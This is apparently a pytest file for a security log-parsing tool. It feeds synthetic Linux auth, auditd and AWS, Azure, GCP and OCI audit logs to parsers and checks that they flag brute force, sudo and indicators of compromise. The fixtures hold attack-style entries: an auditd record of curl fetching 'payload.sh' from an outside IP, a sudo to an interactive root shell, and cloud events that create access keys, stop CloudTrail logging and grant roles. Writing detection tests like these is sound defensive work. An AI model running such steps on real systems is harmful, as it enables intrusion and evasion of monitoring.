from src.parsers.cloud_parser import parse_cloud_logs
from src.parsers.linux_parser import parse_linux_logs


def test_parse_linux_syslog_bruteforce_and_sudo(tmp_path):
    log_file = tmp_path / "auth.log"
    lines = [
        f"Oct 12 10:00:0{i} web-01 sshd[1234]: Failed password for invalid user admin from 203.0.113.45 port 51234 ssh2"
        for i in range(6)
    ]
    lines.append("Oct 12 10:01:00 web-01 sshd[1235]: Accepted publickey for deploy from 10.0.1.25 port 55110 ssh2")
    lines.append("Oct 12 10:02:00 web-01 sudo: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash -i")
    log_file.write_text("\n".join(lines))

    artifacts = parse_linux_logs(str(log_file))
    types = [a.source_type for a in artifacts]

    assert "LINUX_SYSLOG_AUTH_FAIL" in types
    assert "LINUX_SSH_BRUTEFORCE" in types
    assert "LINUX_SYSLOG_AUTH_SUCCESS" in types
    assert "LINUX_SYSLOG_SUDO" in types

    brute = next(a for a in artifacts if a.source_type == "LINUX_SSH_BRUTEFORCE")
    assert brute.ioc_detected == "203.0.113.45"


def test_parse_linux_auditd_execve(tmp_path):
    audit_file = tmp_path / "audit.log"
    audit_file.write_text(
        'type=EXECVE msg=audit(1728720000.123:101): argc=3 a0="curl" a1="http://198.51.100.20/payload.sh" a2="-s"\n'
    )
    artifacts = parse_linux_logs(str(audit_file))
    assert len(artifacts) == 1
    assert artifacts[0].source_type == "LINUX_AUDITD_EXECVE"
    assert artifacts[0].ioc_detected == "198.51.100.20"


def test_parse_aws_cloudtrail(tmp_path):
    ct_file = tmp_path / "cloudtrail.json"
    ct_file.write_text(
        """{
  "Records": [
    {
      "eventTime": "2026-10-12T12:00:00Z",
      "eventSource": "iam.amazonaws.com",
      "eventName": "CreateAccessKey",
      "awsRegion": "us-east-1",
      "sourceIPAddress": "185.220.101.5",
      "userIdentity": {"type": "IAMUser", "userName": "compromised-dev"},
      "requestParameters": {"userName": "admin-backup"}
    },
    {
      "eventTime": "2026-10-12T12:05:00Z",
      "eventSource": "cloudtrail.amazonaws.com",
      "eventName": "StopLogging",
      "awsRegion": "us-east-1",
      "sourceIPAddress": "185.220.101.5",
      "userIdentity": {"type": "IAMUser", "userName": "compromised-dev"}
    }
  ]
}"""
    )
    artifacts = parse_cloud_logs(str(ct_file))
    assert len(artifacts) == 2
    assert all(a.source_type == "CLOUD_AWS_CLOUDTRAIL" for a in artifacts)
    assert artifacts[0].ioc_detected == "185.220.101.5"
    assert artifacts[0].user == "compromised-dev"


def test_parse_azure_activity_log(tmp_path):
    az_file = tmp_path / "azure_activity.json"
    az_file.write_text(
        """[
  {
    "eventTimestamp": "2026-10-12T13:00:00Z",
    "operationName": {"value": "Microsoft.Authorization/roleAssignments/write"},
    "caller": "attacker@contoso.onmicrosoft.com",
    "callerIpAddress": "45.33.32.156",
    "status": {"value": "Succeeded"},
    "resourceId": "/subscriptions/000/providers/Microsoft.Authorization/roleAssignments/abc"
  }
]"""
    )
    artifacts = parse_cloud_logs(str(az_file))
    assert len(artifacts) == 1
    assert artifacts[0].source_type == "CLOUD_AZURE_ACTIVITY"
    assert artifacts[0].ioc_detected == "45.33.32.156"


def test_parse_gcp_audit_log(tmp_path):
    gcp_file = tmp_path / "gcp_audit.json"
    gcp_file.write_text(
        """{
  "entries": [
    {
      "timestamp": "2026-10-12T14:00:00Z",
      "logName": "projects/sec-prod/logs/cloudaudit.googleapis.com%2Factivity",
      "resource": {"type": "project"},
      "protoPayload": {
        "serviceName": "iam.googleapis.com",
        "methodName": "SetIamPolicy",
        "authenticationInfo": {"principalEmail": "intruder@external.org"},
        "requestMetadata": {"callerIp": "198.51.100.88"},
        "resourceName": "projects/sec-prod"
      }
    }
  ]
}"""
    )
    artifacts = parse_cloud_logs(str(gcp_file))
    assert len(artifacts) == 1
    assert artifacts[0].source_type == "CLOUD_GCP_AUDIT"
    assert artifacts[0].user == "intruder@external.org"
    assert artifacts[0].ioc_detected == "198.51.100.88"


def test_parse_oci_audit_log(tmp_path):
    oci_file = tmp_path / "oci_audit.json"
    oci_file.write_text(
        """[
  {
    "cloudEventsVersion": "0.1",
    "eventTime": "2026-10-12T15:00:00Z",
    "eventType": "com.oraclecloud.identitycontrolplane.CreateApiKey",
    "data": {
      "eventName": "CreateApiKey",
      "compartmentName": "prod-compartment",
      "resourceName": "admin-key",
      "identity": {
        "principalName": "oci-admin",
        "ipAddress": "203.0.113.99"
      },
      "response": {"status": "200"}
    }
  }
]"""
    )
    artifacts = parse_cloud_logs(str(oci_file))
    assert len(artifacts) == 1
    assert artifacts[0].source_type == "CLOUD_OCI_AUDIT"
    assert artifacts[0].user == "oci-admin"
    assert artifacts[0].ioc_detected == "203.0.113.99"
